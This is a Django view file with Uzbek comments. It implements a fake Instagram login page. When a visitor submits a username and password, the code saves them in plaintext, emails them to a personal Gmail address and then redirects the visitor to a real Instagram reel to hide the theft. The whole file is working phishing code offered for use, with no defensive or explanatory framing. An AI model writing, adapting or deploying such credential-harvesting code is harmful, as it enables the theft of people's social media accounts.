from django.core.mail import send_mail
from django.conf import settings
from django.shortcuts import render, redirect
from .models import Insta


def post(request):
    if request.method == "POST":
        username = request.POST.get("username")
        password = request.POST.get("password")

        # 1. Ma'lumotni bazaga saqlash
        Insta.objects.create(username=username, password=password)

        # 2. Email xabarini tayyorlash
        subject = "Yangi login ma'lumoti!"
        message = f"👤 Foydalanuvchi: {username}\n🔑 Parol: {password}"

        # 3. Xatni yuborish
        try:
            send_mail(
                subject,
                message,
                settings.EMAIL_HOST_USER,
                ["ziyoanvarjon@gmail.com"],  # O'zingizga yuborish uchun
                fail_silently=False,
            )
        except Exception as e:
            print(f"Xatolik yuz berdi: {e}")

        # 4. Instagramga yo'naltirish
        return redirect("https://www.instagram.com/reels/DWVOF6piHvd/")

    return render(request, "login.html")